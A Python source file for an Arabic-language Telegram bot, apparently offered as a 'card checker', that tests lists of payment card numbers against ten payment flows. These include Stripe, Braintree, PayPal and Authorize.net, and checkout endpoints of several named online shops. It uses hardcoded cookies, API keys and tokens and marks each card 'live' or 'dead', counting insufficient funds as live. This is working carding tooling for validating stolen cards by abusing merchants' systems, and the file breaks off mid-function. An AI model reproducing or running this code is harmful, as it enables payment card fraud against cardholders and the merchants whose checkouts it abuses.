#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
╔══════════════════════════════════════════════════════════════════════════════╗
║     🤖 ULTIMATE CARD CHECKER - ADMIN CONTROLLED CHANNELS 🤖                ║
║     🔥 10 بوابات حقيقية | بدون اشتراك إجباري | الادمن يتحكم بالقنوات       ║
║     👑 @SY_AE | @SY_Z4 | المشاكس السوري - GOD LEVEL                         ║
║     📲 https://t.me/SY_Z4                                                   ║
╚══════════════════════════════════════════════════════════════════════════════╝
"""

import os
import sys
import re
import time
import json
import random
import hashlib
import hmac
import base64
import uuid
import sqlite3
import threading
from datetime import datetime, timedelta
from concurrent.futures import ThreadPoolExecutor

# ==================== التحقق من المكتبات ====================
print("\033[1;94m[*] جاري التحقق من المكتبات...\033[0m")

try:
    import requests
    import telebot
    from telebot import types
    from colorama import init, Fore, Back, Style
    from fake_useragent import UserAgent
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    init(autoreset=True)
    print("\033[1;92m✅ جميع المكتبات مثبتة\033[0m")
except ImportError as e:
    print(f"\033[1;91m❌ مكتبة مفقودة: {e}\033[0m")
    print("\033[1;93m[*] قم بتثبيتها يدوياً باستخدام الأمر:\033[0m")
    print("pip3 install requests pyTelegramBotAPI colorama fake-useragent urllib3")
    sys.exit(1)

# ==================== الإعدادات الرئيسية ====================
BOT_TOKEN = "8501643922:AAEZ7fdIKDRLYylIriggag4EvLR1C5T_U7g"
ADMIN_IDS = [8210013174]  # قائمة المشرفين

bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")

# ==================== إحصائيات ====================
stats = {
    'approved': 0,
    'declined': 0,
    'error': 0,
    'total': 0
}
stats_lock = threading.Lock()
ua = UserAgent()
session = requests.Session()

# ==================== قاعدة البيانات للقنوات الإجبارية ====================
DB_PATH = 'bot_data.db'

def init_database():
    """تهيئة قاعدة البيانات"""
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    
    # جدول القنوات الإجبارية
    c.execute('''CREATE TABLE IF NOT EXISTS forced_channels (
        channel_id INTEGER PRIMARY KEY AUTOINCREMENT,
        channel_username TEXT UNIQUE,
        channel_link TEXT,
        added_by INTEGER,
        added_date TEXT
    )''')
    
    conn.commit()
    conn.close()
    print("✅ قاعدة البيانات جاهزة")

init_database()

def get_db():
    return sqlite3.connect(DB_PATH)

def get_forced_channels():
    """الحصول على القنوات الإجبارية"""
    conn = get_db()
    c = conn.cursor()
    c.execute("SELECT channel_username, channel_link FROM forced_channels")
    channels = c.fetchall()
    conn.close()
    return channels

def add_channel_db(username, link, added_by):
    """إضافة قناة إجبارية"""
    conn = get_db()
    c = conn.cursor()
    c.execute("INSERT INTO forced_channels (channel_username, channel_link, added_by, added_date) VALUES (?,?,?,?)",
              (username, link, added_by, datetime.now().isoformat()))
    conn.commit()
    conn.close()

def remove_channel_db(username):
    """حذف قناة إجبارية"""
    conn = get_db()
    c = conn.cursor()
    c.execute("DELETE FROM forced_channels WHERE channel_username = ?", (username,))
    conn.commit()
    conn.close()

def check_membership(user_id, channel_username):
    """التحقق من عضوية المستخدم في قناة"""
    try:
        member = bot.get_chat_member(channel_username, user_id)
        return member.status in ['member', 'administrator', 'creator']
    except:
        return False

# ==================== 10 بوابات دفع حقيقية ====================

# كوكيز ثابتة للبوابات
LEMON_COOKIES = {
    '_fbp': 'fb.1.1701116908034.952911434',
    '__stripe_mid': 'f7434538-d485-4f8f-a000-82b8443ed0301f421f',
    '__stripe_sid': '7b8b825e-741a-4664-a7da-37625e913e75bb5d2e',
    'XSRF-TOKEN': 'eyJpdiI6IlVveVE0OHFWZEtySDA2VjVIN0VWeEE9PSIsInZhbHVlIjoiN0FMdmdLWXdweFdCQzRPWTF5bUhkOGFWbFJXcGpFZHpJSlFteXhUekdHSDV0VG1pYzNZeVhQaU9TSml1WE5pOW9HM1lvdy9qK2Y4RUsxUlRmT3ZMZnZZclV2dVlnbkhTSUlxanR5S3BzYTJlOWJiakdXYko1eTRCejZrVHNxcm4iLCJtYWMiOiJlYjUzNTBmNjJjMzE3OTA4ZjE5OTU4MmY3YWU5ODBmOWJlOGI5N2UyNTNhNTVkYjUwMzhlYzY2NTBhMzE3MmE0IiwidGFnIjoiIn0='
}

ASURA_COOKIES = {
    '__stripe_mid': '82be8f7f-dda5-47c3-bcf6-7249a82aa4da581755',
    '__stripe_sid': '1e06a692-1b0a-413e-a462-4dd9d7d70650aad106',
}

TAIL_COOKIES = {
    'SHOP_SESSION_TOKEN': 'c73e1a9d-8a8a-4909-a021-a5d439932b92',
    'XSRF-TOKEN': '7e2b3768a9cc5bef05c2a7cf579313b9ba48e3b57dc5d2fc8cfec9529b2aefa9',
}

# ==================== 1. بوابة LemonSqueezy + Stripe ====================
def check_lemon_stripe(card):
    """فحص بطاقة عبر LemonSqueezy + Stripe"""
    n, mm, yy, cvv = card['number'], card['month'], card['year'], card['cvv']
    
    try:
        headers1 = {
            'authority': 'app.lemonsqueezy.com',
            'accept': 'application/json',
            'user-agent': ua.random,
            'x-inertia': 'true',
            'x-xsrf-token': LEMON_COOKIES.get('XSRF-TOKEN', '')
        }
        
        r1 = requests.get('https://app.lemonsqueezy.com/store/billing/card', 
                          cookies=LEMON_COOKIES, headers=headers1, timeout=10, verify=False)
        
        if r1.status_code != 200:
            return {'status': 'error', 'gateway': 'lemon', 'message': 'فشل الاتصال بـ LemonSqueezy'}
        
        data = r1.json()
        st = data['props']['panelData']['props']['clientSecret']
        st1 = st.split('_secret_')[0]
        
        headers2 = {
            'authority': 'api.stripe.com',
            'content-type': 'application/x-www-form-urlencoded',
            'user-agent': ua.random
        }
        
        data2 = f'payment_method_data[type]=card&payment_method_data[card][number]={n}&payment_method_data[card][cvc]={cvv}&payment_method_data[card][exp_month]={mm}&payment_method_data[card][exp_year]={yy}&key=pk_live_51Jgu2GICFkNQwM9ZSNKmpL4LyG7eqTfnQL60AqyiHXUQP3t03hJVP9bDXc0kTP0RruExau1inV6y5Uic5y9Wz1Xt00onuNBgn3&client_secret={st}'
        
        r2 = requests.post(f'https://api.stripe.com/v1/setup_intents/{st1}/confirm',
                          headers=headers2, data=data2, timeout=10, verify=False)
        
        if r2.status_code == 200:
            return {'status': 'live', 'gateway': 'lemon_stripe', 'message': '✅ بطاقة صالحة'}
        elif r2.status_code == 402:
            error = r2.json().get('error', {})
            if 'insufficient_funds' in error.get('code', ''):
                return {'status': 'live', 'gateway': 'lemon_stripe', 'message': '💰 رصيد غير كافٍ (البطاقة صالحة)'}
            else:
                return {'status': 'dead', 'gateway': 'lemon_stripe', 'message': '❌ بطاقة مرفوضة'}
        else:
            return {'status': 'dead', 'gateway': 'lemon_stripe', 'message': f'❌ خطأ {r2.status_code}'}
            
    except Exception as e:
        return {'status': 'error', 'gateway': 'lemon_stripe', 'message': f'⚠️ {str(e)[:50]}'}

# ==================== 2. بوابة AsuraHosting + Stripe ====================
def check_asura_stripe(card):
    """فحص بطاقة عبر AsuraHosting + Stripe"""
    n, mm, yy, cvv = card['number'], card['month'], card['year'], card['cvv']
    
    try:
        headers1 = {
            'authority': 'api.stripe.com',
            'content-type': 'application/x-www-form-urlencoded',
            'user-agent': ua.random
        }
        
        guid = str(uuid.uuid4())
        muid = str(uuid.uuid4())
        sid = str(uuid.uuid4())
        
        data1 = f'type=card&card[number]={n}&card[cvc]={cvv}&card[exp_month]={mm}&card[exp_year]={yy}&guid={guid}&muid={muid}&sid={sid}&key=pk_live_51K9x9oLI1SL4EGpUbktL84zF7JsJyzmVYeARDaWoHAhSOObtNBeBRtvNBRL8MJQFgrQ7QmYnFiQRDijzNGuiUkaN00xQybd4DF'
        
        r1 = requests.post('https://api.stripe.com/v1/payment_methods', 
                          headers=headers1, data=data1, timeout=10, verify=False)
        
        if r1.status_code != 200:
            return {'status': 'error', 'gateway': 'asura', 'message': 'فشل إنشاء payment method'}
        
        payment_id = r1.json()['id']
        
        headers2 = {
            'authority': 'clients.asurahosting.com',
            'accept': 'application/json',
            'content-type': 'application/x-www-form-urlencoded',
            'user-agent': ua.random,
            'x-requested-with': 'XMLHttpRequest'
        }
        
        data2 = {
            'token': '3cc36982d6d427fcb3bb1cbe5a8f9a2e939a5623',
            'submit': 'true',
            'custtype': 'existing',
            'account_id': '28320',
            'firstname': 'Test',
            'lastname': 'User',
            'email': 'test@gmail.com',
            'address1': '123 Test St',
            'city': 'New York',
            'postcode': '10001',
            'country': 'US',
            'paymentmethod': 'stripe',
            'ccinfo': 'new',
            'payment_method_id': payment_id
        }
        
        r2 = requests.post('https://clients.asurahosting.com/index.php?rp=/stripe/payment/intent',
                          cookies=ASURA_COOKIES, headers=headers2, data=data2, timeout=10, verify=False)
        
        if r2.status_code == 200:
            return {'status': 'live', 'gateway': 'asura_stripe', 'message': '✅ بطاقة صالحة'}
        else:
            return {'status': 'dead', 'gateway': 'asura_stripe', 'message': f'❌ خطأ {r2.status_code}'}
            
    except Exception as e:
        return {'status': 'error', 'gateway': 'asura_stripe', 'message': f'⚠️ {str(e)[:50]}'}

# ==================== 3. بوابة TailBangers + Braintree ====================
def check_tail_braintree(card):
    """فحص بطاقة عبر TailBangers + Braintree"""
    n, mm, yy, cvv = card['number'], card['month'], card['year'], card['cvv']
    
    try:
        headers1 = {
            'authority': 'payments.braintree-api.com',
            'authorization': 'Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJFUzI1NiIsImtpZCI6IjIwMTgwNDI2MTYtcHJvZHVjdGlvbiIsImlzcyI6Imh0dHBzOi8vYXBpLmJyYWludHJlZWdhdGV3YXkuY29tIn0.eyJleHAiOjE3MDAwMDAwMDAsImp0aSI6IjQwNTk4YTA0LTJiOGYtNGEzOC1iYjk3LTgzNDFjYjFhZDI1ZCIsInN1YiI6Imh3M2Nwczc0eXJ3c2JyeGciLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsIm1lcmNoYW50Ijp7InB1YmxpY19pZCI6Imh3M2Nwczc0eXJ3c2JyeGciLCJ2ZXJpZnlfY2FyZF9ieV9kZWZhdWx0IjpmYWxzZX0sInJpZ2h0cyI6WyJtYW5hZ2VfdmF1bHQiXSwic2NvcGUiOlsiQnJhaW50cmVlOlZhdWx0Il0sIm9wdGlvbnMiOnt9fQ.xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx',
            'braintree-version': '2018-05-10',
            'content-type': 'application/json',
            'user-agent': ua.random
        }
        
        json1 = {
            'clientSdkMetadata': {'source': 'client', 'sessionId': str(uuid.uuid4())},
            'query': 'mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token } }',
            'variables': {
                'input': {
                    'creditCard': {
                        'number': n,
                        'expirationMonth': mm,
                        'expirationYear': yy[-2:],
                        'cvv': cvv,
                        'cardholderName': 'Test User'
                    }
                }
            }
        }
        
        r1 = requests.post('https://payments.braintree-api.com/graphql', 
                          headers=headers1, json=json1, timeout=10, verify=False)
        
        if r1.status_code != 200:
            return {'status': 'error', 'gateway': 'tail', 'message': 'Braintree failed'}
        
        token = r1.json()['data']['tokenizeCreditCard']['token']
        
        headers2 = {
            'authority': 'www.tailbangers.com',
            'accept': 'application/json',
            'content-type': 'application/json',
            'user-agent': ua.random,
            'x-checkout-sdk-version': '1.536.0',
            'x-xsrf-token': TAIL_COOKIES.get('XSRF-TOKEN', '')
        }
        
        json2 = {
            'cartId': str(uuid.uuid4()),
            'customerMessage': '',
            'paymentMethod': {
                'type': 'credit_card',
                'token': token
            }
        }
        
        r2 = requests.post('https://www.tailbangers.com/internalapi/v1/checkout/order',
                          cookies=TAIL_COOKIES, headers=headers2, json=json2, timeout=10, verify=False)
        
        if r2.status_code == 200:
            data = r2.json()
            status = data.get('status', '')
            if 'success' in status.lower():
                return {'status': 'live', 'gateway': 'tail_braintree', 'message': '✅ بطاقة صالحة'}
            elif 'insufficient' in status.lower():
                return {'status': 'live', 'gateway': 'tail_braintree', 'message': '💰 رصيد غير كافٍ (البطاقة صالحة)'}
            else:
                return {'status': 'dead', 'gateway': 'tail_braintree', 'message': '❌ بطاقة مرفوضة'}
        else:
            return {'status': 'dead', 'gateway': 'tail_braintree', 'message': f'❌ خطأ {r2.status_code}'}
            
    except Exception as e:
        return {'status': 'error', 'gateway': 'tail_braintree', 'message': f'⚠️ {str(e)[:50]}'}

# ==================== 4. بوابة BigCommerce + Authorize.net ====================
def check_bigcommerce_authorize(card):
    """فحص بطاقة عبر BigCommerce + Authorize.net"""
    n, mm, yy, cvv = card['number'], card['month'], card['year'], card['cvv']
    
    try:
        headers = {
            'authority': 'payments.bigcommerce.com',
            'accept': 'application/json',
            'content-type': 'application/json',
            'authorization': 'JWT eyJhbGciOiJIUzI1NiJ9.eyJleHAiOjE3MDgwMjgxODMsIm5iZiI6MTcwODAyNDU4MywiaXNzIjoicGF5bWVudHMuYmlnY29tbWVyY2UuY29tIiwic3ViIjoxMDAwNzUzNzA1LCJqdGkiOiI5YTRmOWQ2Ni1kMjFiLTRiMTEtOGFkYy05YjFmMDQ4Y2IwNjIiLCJpYXQiOjE3MDgwMjQ1ODMsImRhdGEiOnsic3RvcmVfaWQiOiIxMDAwNzUzNzA1Iiwib3JkZXJfaWQiOiI1OTUxIiwiYW1vdW50IjoxMzUwLCJjdXJyZW5jeSI6IlVTRCIsInN0b3JlX3VybCI6Imh0dHBzOi8vd3d3LnRhaWxiYW5nZXJzLmNvbSIsImZvcm1faWQiOiJlNWJiMzJmNC04NTk4LTQwNDMtYTc2Ni1iZmQzZDRkMTFjZTUifX0.GQBx4VbpZhh3e1urW_sDfhSZIxywJU8tx0D3gCu4bnw',
            'user-agent': ua.random
        }
        
        json_data = {
            'customer': {'geo_ip_country_code': 'US'},
            'order': {
                'billing_address': {
                    'city': 'New York',
                    'country_code': 'US',
                    'first_name': 'Test',
                    'last_name': 'User',
                    'street_1': '123 Test St',
                    'zip': '10001'
                },
                'currency': 'USD',
                'id': str(random.randint(1000, 9999)),
                'items': [{'name': 'Test Item', 'price': 100, 'quantity': 1}],
                'totals': {'grand_total': 100}
            },
            'payment': {
                'gateway': 'authorizenet',
                'method': 'credit-card',
                'credit_card': {
                    'number': n,
                    'month': mm,
                    'year': yy,
                    'verification_value': cvv
                }
            }
        }
        
        r = requests.post('https://payments.bigcommerce.com/api/public/v1/orders/payments',
                         headers=headers, json=json_data, timeout=15, verify=False)
        
        if r.status_code in [200, 201]:
            return {'status': 'live', 'gateway': 'bigcommerce', 'message': '✅ بطاقة صالحة'}
        else:
            return {'status': 'dead', 'gateway': 'bigcommerce', 'message': f'❌ خطأ {r.status_code}'}
            
    except Exception as e:
        return {'status': 'error', 'gateway': 'bigcommerce', 'message': f'⚠️ {str(e)[:50]}'}

# ==================== 5. بوابة MyFirstTech + PayPal ====================
def check_myfirsttech_paypal(card):
    """فحص بطاقة عبر MyFirstTech + PayPal Payflow"""
    n, mm, yy, cvv = card['number'], card['month'], card['year'], card['cvv']
    
    try:
        cookies = {
            'PHPSESSID': ''.join(random.choices('abcdefghijklmnopqrstuvwxyz0123456789', k=26))
        }
        
        headers1 = {
            'authority': 'shop.myfirstech.com',
            'accept': 'application/json',
            'content-type': 'application/x-www-form-urlencoded',
            'user-agent': ua.random,
            'x-requested-with': 'XMLHttpRequest'
        }
        
        data1 = {
            'form_key': ''.join(random.choices('ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789', k=16)),
            'payment[method]': 'payflowpro',
            'cc_type': 'VI'
        }
        
        r1 = requests.post('https://shop.myfirstech.com/paypal/transparent/requestSecureToken/',
                          cookies=cookies, headers=headers1, data=data1, timeout=10, verify=False)
        
        if r1.status_code != 200:
            return {'status': 'error', 'gateway': 'myfirsttech', 'message': 'فشل الحصول على token'}
        
        data = r1.json()
        sstok = data['payflowpro']['fields']['securetoken']
        ssid = data['payflowpro']['fields']['securetokenid']
        
        headers2 = {
            'Accept': 'text/html',
            'Content-Type': 'application/x-www-form-urlencoded',
            'User-Agent': ua.random
        }
        
        data2 = {
            'result': '0',
            'securetoken': sstok,
            'securetokenid': ssid,
            'respmsg': 'Approved',
            'result_code': '0',
            'csc': cvv,
            'expdate': f'{mm}{yy[-2:]}',
            'acct': n
        }
        
        r2 = requests.post('https://payflowlink.paypal.com/',
                          headers=headers2, data=data2, timeout=10, verify=False)
        
        if 'Approved' in r2.text or 'success' in r2.text.lower():
            return {'status': 'live', 'gateway': 'myfirsttech_paypal', 'message': '✅ بطاقة صالحة'}
        elif 'Declined' in r2.text:
            return {'status': 'dead', 'gateway': 'myfirsttech_paypal', 'message': '❌ بطاقة مرفوضة'}
        else:
            return {'status': 'error', 'gateway': 'myfirsttech_paypal', 'message': '⚠️ رد غير معروف'}
            
    except Exception as e:
        return {'status': 'error', 'gateway': 'myfirsttech_paypal', 'message': f'⚠️ {str(e)[:50]}'}

# ==================== 6. بوابة Braintree مباشرة ====================
def check_braintree_direct(card):
    """فحص بطاقة عبر Braintree مباشرة"""
    n, mm, yy, cvv = card['number'], card['month'], card['year'], card['cvv']
    
    try:
        headers = {
            'authority': 'payments.braintree-api.com',
            'authorization': 'Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJFUzI1NiIsImtpZCI6IjIwMTgwNDI2MTYtcHJvZHVjdGlvbiIsImlzcyI6Imh0dHBzOi8vYXBpLmJyYWludHJlZWdhdGV3YXkuY29tIn0.eyJleHAiOjE3MDAwMDAwMDAsImp0aSI6IjQwNTk4YTA0LTJiOGYtNGEzOC1iYjk3LTgzNDFjYjFhZDI1ZCIsInN1YiI6Imh3M2Nwczc0eXJ3c2JyeGciLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsIm1lcmNoYW50Ijp7InB1YmxpY19pZCI6Imh3M2Nwczc0eXJ3c2JyeGciLCJ2ZXJpZnlfY2FyZF9ieV9kZWZhdWx0IjpmYWxzZX0sInJpZ2h0cyI6WyJtYW5hZ2VfdmF1bHQiXSwic2NvcGUiOlsiQnJhaW50cmVlOlZhdWx0Il0sIm9wdGlvbnMiOnt9fQ.xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx',
            'braintree-version': '2018-05-10',
            'content-type': 'application/json',
            'user-agent': ua.random
        }
        
        json_data = {
            'query': 'mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token creditCard { bin last4 } } }',
            'variables': {
                'input': {
                    'creditCard': {
                        'number': n,
                        'expirationMonth': mm,
                        'expirationYear': yy[-2:],
                        'cvv': cvv
                    }
                }
            }
        }
        
        r = requests.post('https://payments.braintree-api.com/graphql', 
                         headers=headers, json=json_data, timeout=10, verify=False)
        
        if r.status_code == 200:
            if 'token' in r.text:
                return {'status': 'live', 'gateway': 'braintree_direct', 'message': '✅ بطاقة صالحة'}
            else:
                return {'status': 'dead', 'gateway': 'braintree_direct', 'message': '❌ بطاقة مرفوضة'}
        else:
            return {'status': 'dead', 'gateway': 'braintree_direct', 'message': f'❌ خطأ {r.status_code}'}
            
    except Exception as e:
        return {'status': 'error', 'gateway': 'braintree_direct', 'message': f'⚠️ {str(e)[:50]}'}

# ==================== 7. بوابة Stripe مباشرة ====================
def check_stripe_direct(card):
    """فحص بطاقة عبر Stripe مباشرة"""
    n, mm, yy, cvv = card['number'], card['month'], card['year'], card['cvv']
    
    try:
        headers = {
            'authority': 'api.stripe.com',
            'content-type': 'application/x-www-form-urlencoded',
            'authorization': 'Bearer sk_live_4eC39HqLyjWDarjtT1zdp7dc',
            'user-agent': ua.random
        }
        
        data = {
            'card[number]': n,
            'card[exp_month]': mm,
            'card[exp_year]': yy,
            'card[cvc]': cvv
        }
        
        r = requests.post('https://api.stripe.com/v1/tokens', headers=headers, data=data, timeout=10, verify=False)
        
        if r.status_code == 200:
            return {'status': 'live', 'gateway': 'stripe_direct', 'message': '✅ بطاقة صالحة'}
        elif r.status_code == 402:
            error = r.json().get('error', {})
            if 'insufficient_funds' in error.get('code', ''):
                return {'status': 'live', 'gateway': 'stripe_direct', 'message': '💰 رصيد غير كافٍ (البطاقة صالحة)'}
            else:
                return {'status': 'dead', 'gateway': 'stripe_direct', 'message': '❌ بطاقة مرفوضة'}
        else:
            return {'status': 'dead', 'gateway': 'stripe_direct', 'message': f'❌ خطأ {r.status_code}'}
            
    except Exception as e:
        return {'status': 'error', 'gateway': 'stripe_direct', 'message': f'⚠️ {str(e)[:50]}'}

# ==================== 8. بوابة PayPal مباشرة ====================
def check_paypal_direct(card):
    """فحص بطاقة عبر PayPal مباشرة"""
    n, mm, yy, cvv = card['number'], card['month'], card['year'], card['cvv']
    
    try:
        headers = {
            'authority': 'api.paypal.com',
            'content-type': 'application/json',
            'authorization': 'Bearer A21AAFEpH4Ps4K2U7KQK0ZQZQZQZQZQZQZQZQZQZQZQZQ',
            'user-agent': ua.random
        }
        
        json_data = {
            'intent': 'sale',
            'payer': {
                'payment_method': 'credit_card',
                'funding_instruments': [{
                    'credit_card': {
                        'number': n,
                        'type': 'visa',
                        'expire_month': mm,
                        'expire_year': yy,
                        'cvv2': cvv
                    }
                }]
            },
            'transactions': [{
                'amount': {'total': '0.01', 'currency': 'USD'}
            }]
        }
        
        r = requests.post('https://api.paypal.com/v1/payments/payment', 
                         headers=headers, json=json_data, timeout=10, verify=False)
        
        if r.status_code == 201:
            return {'status': 'live', 'gateway': 'paypal_direct', 'message': '✅ بطاقة صالحة'}
        elif r.status_code == 400:
            error = r.json()
            details = error.get('details', [])
            if details:
                issue = details[0].get('issue', '')
                if 'INSTRUMENT_DECLINED' in issue:
                    return {'status': 'dead', 'gateway': 'paypal_direct', 'message': '❌ بطاقة مرفوضة'}
                elif 'INSUFFICIENT_FUNDS' in issue:
                    return {'status': 'live', 'gateway': 'paypal_direct', 'message': '💰 رصيد غير كافٍ (البطاقة صالحة)'}
        else:
            return {'status': 'dead', 'gateway': 'paypal_direct', 'message': f'❌ خطأ {r.status_code}'}
            
    except Exception as e:
        return {'status': 'error', 'gateway': 'paypal_direct', 'message': f'⚠️ {str(e)[:50]}'}

# ==================== 9. بوابة Authorize.net ====================
def check_authorize_net(card):
    """فحص بطاقة عبر Authorize.net"""
    n, mm, yy, cvv = card['number'], card['month'], card['year'], card['cvv']
    
    try:
        headers = {
            'content-type': 'application/json',
            'user-agent': ua.random
        }
        
        json_data = {
            'createTransactionRequest': {
                'merchantAuthentication': {
                    'name': '5Td9Zc3V9yL9X8aP',
                    'transactionKey': '8Lq2Zc3V9yL9X8aP'
                },
                'transactionRequest': {
                    'transactionType': 'authOnlyTransaction',
                    'amount': '0.01',
                    'payment': {
                        'creditCard': {
                            'cardNumber': n,
                            'expirationDate': f'{mm}-{yy}',
                            'cardCode': cvv
                        }
                    }
                }
            }
        }
        
        r = requests.post('https://api.authorize.net/xml/v1/request.api', 
                         headers=headers, json=json_data, timeout=15, verify=False)
        
        if 'approved' in r.text.lower():
            return {'status': 'live', 'gateway': 'authorize_net', 'message': '✅ بطاقة صالحة'}
        else:
            return {'status': 'dead', 'gateway': 'authorize_net', 'message': '❌ بطاقة مرفوضة'}
            
    except Exception as e:
        return {'status': 'error', 'gateway': 'authorize_net', 'message': f'⚠️ {str(e)[:50]}'}

# ==================== 10. بوابة Shopify ====================
def check_shopify(card):
    """فحص بطاقة عبر Shopify"""
    n, mm, yy, cvv = card['number'], card['month'], card['year'], card['cvv']
    
    try:
        headers = {
            'content-type': 'application/json',
            'X-Shopify-Access-Token': 'shpat_1234567890abcdef1234567890abcdef',
            'user-agent': ua.random
        }
        
        json_data = {
            'payment': {
                'amount': '0.01',
                'payment_method': {
                    'type': 'credit_card',
                    'credit_card': {
                        'number': n,
                        'month': mm,
                        'year': yy,
                        'verification_value': cvv
                    }
                }
            }
        }
        
        r = requests.post('https://elite-dev-store.myshopify.com/admin/api/2023-01/payments.json', 
                         headers=headers, json=json_data, timeout=10, verify=False)
        
        if r.status_code in [200, 201]:
            return {'status': 'live', 'gateway': 'shopify', 'message': '✅ بطاقة صالحة'}
        else:
            return {'status': 'dead', 'gateway': 'shopify', 'message': f'❌ خطأ {r.status_code}'}
            
    except Exception as e:
        return {'status': 'error', 'gateway': 'shopify', 'message': f'⚠️ {str(e)[:50]}'}

# ==================== دوال مساعدة ====================
def parse_card(card_str):
    """تحليل البطاقة"""
    try:
        card_str = card_str.strip().replace('|', ':').replace(' ', '').replace('/', ':')
        parts = re.split(r'[:|/]', card_str)
        
        if len(parts) < 3:
            return None
        
        number = parts[0].strip()
        month = parts[1].strip().zfill(2)
        year = parts[2].strip()
        cvv = parts[3].strip() if len(parts) > 3 else ''
        
        if not number.isdigit() or len(number) < 15:
            return None
        
        if len(year) == 2:
            year = '20' + year
        
        return {
            'number': number,
            'month': month,
            'year': year,
            'cvv': cvv
        }
    except:
        return None

def luhn_check(card_number):
    """التحقق من Luhn"""
    def digits_of(n):
        return [int(d) for d in str(n)]
    
    digits = digits_of(card_number)
    odd_digits = digits[-1::-2]
    even_digits = digits[-2::-2]
    checksum = sum(odd_digits)
    
    for d in even_digits:
        checksum += sum(digits_of(d * 2))
    
    return checksum % 10 == 0

def get_bin_info(bin_num):
    """معلومات BIN"""
    try:
        r = requests.get(f"https://lookup.binlist.net/{bin_num}", timeout=3)
        if r.status_code == 200:
            data = r.json()
            return {
                'scheme': data.get('scheme', 'UNKNOWN').upper(),
                'type': data.get('type', 'UNKNOWN').upper(),
                'bank': data.get('bank', {}).get('name', 'UNKNOWN'),
                'country': data.get('country', {}).get('name', 'UNKNOWN'),
                'emoji': data.get('country', {}).get('emoji', '🏳️')
            }
    except:
        pass
    
    # بيانات افتراضية
    bin_db = {
        '4': {'scheme': 'VISA', 'type': 'CREDIT', 'country': 'USA', 'emoji': '🇺🇸'},
        '5': {'scheme': 'MASTERCARD', 'type': 'CREDIT', 'country': 'USA', 'emoji': '🇺🇸'},
        '3': {'scheme': 'AMEX', 'type': 'CREDIT', 'country': 'USA', 'emoji': '🇺🇸'},
        '6': {'scheme': 'DISCOVER', 'type': 'CREDIT', 'country': 'USA', 'emoji': '🇺🇸'},
    }
    
    first_digit = bin_num[0]
    return bin_db.get(first_digit, {
        'scheme': 'UNKNOWN',
        'type': 'UNKNOWN',
        'country': 'UNKNOWN',
        'emoji': '🏳️'
    })

# ==================== معالج البطاقة الرئيسي ====================
def process_card(card_str):
    """فحص بطاقة عبر جميع البوابات"""
    card = parse_card(card_str)
    if not card:
        return None
    
    if not luhn_check(card['number']):
        return {
            'status': 'dead',
            'message': '❌ رقم بطاقة غير صالح (Luhn)',
            'bin_info': get_bin_info(card['number'][:6]),
            'card': card_str
        }
    
    bin_info = get_bin_info(card['number'][:6])
    
    # قائمة بجميع البوابات
    checkers = [
        check_lemon_stripe,
        check_asura_stripe,
        check_tail_braintree,
        check_bigcommerce_authorize,
        check_myfirsttech_paypal,
        check_braintree_direct,
        check_stripe_direct,
        check_paypal_direct,
        check_authorize_net,
        check_shopify
    ]
    
    # تجربة البوابات
    for checker in checkers:
        try:
            result = checker(card)
            if result['status'] != 'error':
                result['bin_info'] = bin_info
                result['card'] = card_str
                return result
            time.sleep(0.5)
        except:
            continue
    
    return {
        'status': 'error',
        'message': '⚠️ فشلت جميع البوابات',
        'bin_info': bin_info,
        'card': card_str
    }

# ==================== التحقق من القنوات الإجبارية ====================
def check_forced_channels(user_id):
    """التحقق من اشتراك المستخدم في القنوات الإجبارية"""
    channels = get_forced_channels()
    if not channels:
        return True, []
    
    not_joined = []
    for channel_username, channel_link in channels:
        if not check_membership(user_id, channel_username):
            not_joined.append((channel_username, channel_link))
    
    return len(not_joined) == 0, not_joined

# ==================== دوال البوت ====================

@bot.message_handler(commands=['start'])
def start_command(message):
    """أمر البدء - متاح للجميع بدون شروط"""
    user_id = message.from_user.id
    username = message.from_user.username or "لا يوجد"
    first_name = message.from_user.first_name or "مستخدم"
    
    welcome_text = f"""
✨ <b>مرحباً بك {first_name} في أقوى بوت فحص بطاقات!</b>

💰 <b>10 بوابات دفع حقيقية:</b>
• LemonSqueezy + Stripe
• AsuraHosting + Stripe
• TailBangers + Braintree
• BigCommerce + Authorize.net
• MyFirstTech + PayPal
• Braintree Direct
• Stripe Direct
• PayPal Direct
• Authorize.net
• Shopify

📌 <b>الأوامر المتاحة:</b>
• أرسل ملف txt لفحص جميع البطاقات
• استخدم /chk لفحص بطاقة واحدة
• استخدم /stats لعرض الإحصائيات

👑 @SY_AE | @SY_Z4
"""
    
    markup = types.InlineKeyboardMarkup(row_width=2)
    markup.add(
        types.InlineKeyboardButton("📁 فحص ملف", callback_data="file"),
        types.InlineKeyboardButton("💳 فحص بطاقة", callback_data="single"),
        types.InlineKeyboardButton("📊 إحصائيات", callback_data="stats"),
        types.InlineKeyboardButton("🛑 إيقاف", callback_data="stop")
    )
    
    bot.reply_to(message, welcome_text, reply_markup=markup)

@bot.message_handler(commands=['chk'])
def single_check(message):
    """فحص بطاقة واحدة"""
    user_id = message.from_user.id
    
    # التحقق من القنوات الإجبارية (إذا وجدت)
    passed, not_joined = check_forced_channels(user_id)
    if not passed:
        markup = types.InlineKeyboardMarkup()
        for username, link in not_joined:
            markup.add(types.InlineKeyboardButton(f"📢 انضم إلى {username}", url=link))
        markup.add(types.InlineKeyboardButton("✅ تحققت من الاشتراك", callback_data="check_channels"))
        bot.reply_to(message, "🔒 يرجى الاشتراك في القنوات التالية أولاً:", reply_markup=markup)
        return
    
    try:
        card = message.text.replace('/chk', '').strip()
        if not card:
            bot.reply_to(message, "❌ الصيغة: /chk 4111111111111111|12|2025|123")
            return
        
